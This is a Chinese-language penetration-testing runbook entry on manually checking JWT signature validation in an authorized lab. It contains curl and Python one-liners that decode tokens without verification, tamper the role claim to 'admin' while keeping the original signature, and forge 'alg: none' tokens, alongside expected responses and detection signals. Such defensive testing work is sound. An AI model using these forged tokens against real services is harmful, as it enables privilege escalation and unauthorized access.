# JWT 手动测试与签名校验（R-WEB-42）

- 服务：HTTP/API 鉴权端点 ｜ 端口：`<PORT>` ｜ 动作：获取、解码、篡改与验证 JWT，检查签名与角色校验 ｜ 工具：`curl`、`jq`、Python `PyJWT` ｜ 适用系统与版本：curl 8.x、PyJWT 2.15.1、Python 3.14（Linux） ｜ 前提：获得授权；拥有测试账号和签发的 JWT；不测试第三方真实令牌 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<TOKEN>`、`<PAYLOAD_B64>` ｜ 证据状态：靶场实测

## 获取令牌与不安全解码

`curl -sS "http://<TARGET_IP>:<PORT>/jwt/token?user=alice&role=user"`
条件：需要获取测试账号的 JWT 并观察响应结构时使用。
作用：返回 JSON 中的 token 字段为 HS256 测试令牌；请求参数只使用授权测试账号，不填入真实用户凭据。
`curl -sS -H "Authorization: Bearer <TOKEN>" "http://<TARGET_IP>:<PORT>/jwt/verify"`
条件：已获得测试令牌并需要确认签名与声明校验通过的基线响应时使用。
作用：正常令牌返回 `valid: true` 与 claims（包含 `sub`、`role`、`exp`），可作为后续篡改对照。
`python3 -c 'import sys,jwt; print(jwt.decode(sys.argv[1], options={"verify_signature": False}))' "<TOKEN>"`
条件：已获得令牌并需要在不验证签名的情况下查看头部和声明结构时使用。
作用：`verify_signature=False` 只解码不验签；本地打印 claims 字典，用于识别 `role`、`sub`、`exp` 等字段所属上下文。

## 篡改与算法分支

`python3 -c 'import sys,json,base64; t=sys.argv[1]; h,p,s=t.split("."); d=json.loads(base64.urlsafe_b64decode(p+"="*(-len(p)%4))); d["role"]="admin"; np=base64.urlsafe_b64encode(json.dumps(d,separators=(",",":")).encode()).rstrip(b"=").decode(); print(h+"."+np+"."+s)' "<TOKEN>" > tampered.jwt`
条件：需要保留原签名、仅修改声明并验证服务端是否真正校验签名时使用。
作用：把 `role` 改为 `admin` 后重新 base64url 编码并保留原签名，生成篡改令牌；签名不变，因此正确实现应拒绝。
`curl -sS -H "Authorization: Bearer $(cat tampered.jwt)" "http://<TARGET_IP>:<PORT>/jwt/admin" -w ' code=%{http_code}\n'`
条件：已构造篡改令牌并请求受保护的管理端点时使用。
作用：本地返回 401 与 `invalid_error=InvalidSignatureError`，说明服务端拒绝未签名变更；若返回 200 则需立即记录为签名校验缺失。
`python3 -c 'import base64,json; h=base64.urlsafe_b64encode(b"{\"alg\":\"none\",\"typ\":\"JWT\"}").rstrip(b"=").decode(); p="<PAYLOAD_B64>"; print(h+"."+p+".")' > none.jwt`
条件：需要验证服务端是否接受 `alg: none` 无签名令牌时使用；`<PAYLOAD_B64>` 取原令牌的 payload 段。
作用：生成无签名令牌；本地请求返回 401 与 `InvalidAlgorithmError: The specified alg value is not allowed`，说明算法白名单生效。
`curl -sS -H "Authorization: Bearer $(cat none.jwt)" "http://<TARGET_IP>:<PORT>/jwt/verify" -w ' code=%{http_code}\n'`
条件：已生成 `alg: none` 令牌并需要验证服务端算法处理时使用。
作用：观察响应是否为拒绝或接受；只记录校验行为，不尝试对非授权服务进行利用。

## 预期输出与失败分支

- 本地正常令牌的 `/jwt/verify` 返回 `{"claims":{"exp":...,"role":"user","sub":"alice"},"valid":true}`；`role=user` 访问 `/jwt/admin` 返回 403 `forbidden`；篡改 role 保留原签名返回 401 `InvalidSignatureError`；`alg: none` 返回 401 `InvalidAlgorithmError`。
- 常见失败包括令牌过期、时钟偏差、缺少 `Authorization` 头、Bearer 格式错误、claims 字段名不同、响应不回显错误类型；JWT 库版本不同也可能导致错误文本差异，应记录状态码与响应体。
- 解码不验签只能用于结构分析，不能作为绕过或提权的证据；只有实际请求受保护端点并观察到越权结果，才可确认鉴权缺陷。
- `jwt_tool` 等辅助工具在本地环境未安装，相关命令按文档核对；无签名/密钥混淆等密码学测试需在授权范围且明确失败分支后记录。

## 对应检测观测

- API 网关或应用日志出现对 `/jwt/verify`、`/jwt/admin` 的请求、篡改令牌、`alg: none`、401/403 响应以及重复失败记录。
- 安全监控可对异常 JWT 头（`alg:none`、未知算法）、签名校验失败、同一用户角色声明变更和短时间多令牌探测告警。
- 若令牌被用于越权，认证日志会显示用户 ID 与声明角色不一致、敏感端点访问和响应状态变化；保留原始请求与响应用于复核。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 curl 与 PyJWT 2.15.1 实测正常校验、篡改签名、`alg: none` 与角色端点；`jwt_tool` 缺失，相关替代流程按文档核对；相关机制见 [JWT安全集成](../../JWT安全集成/README.md)。
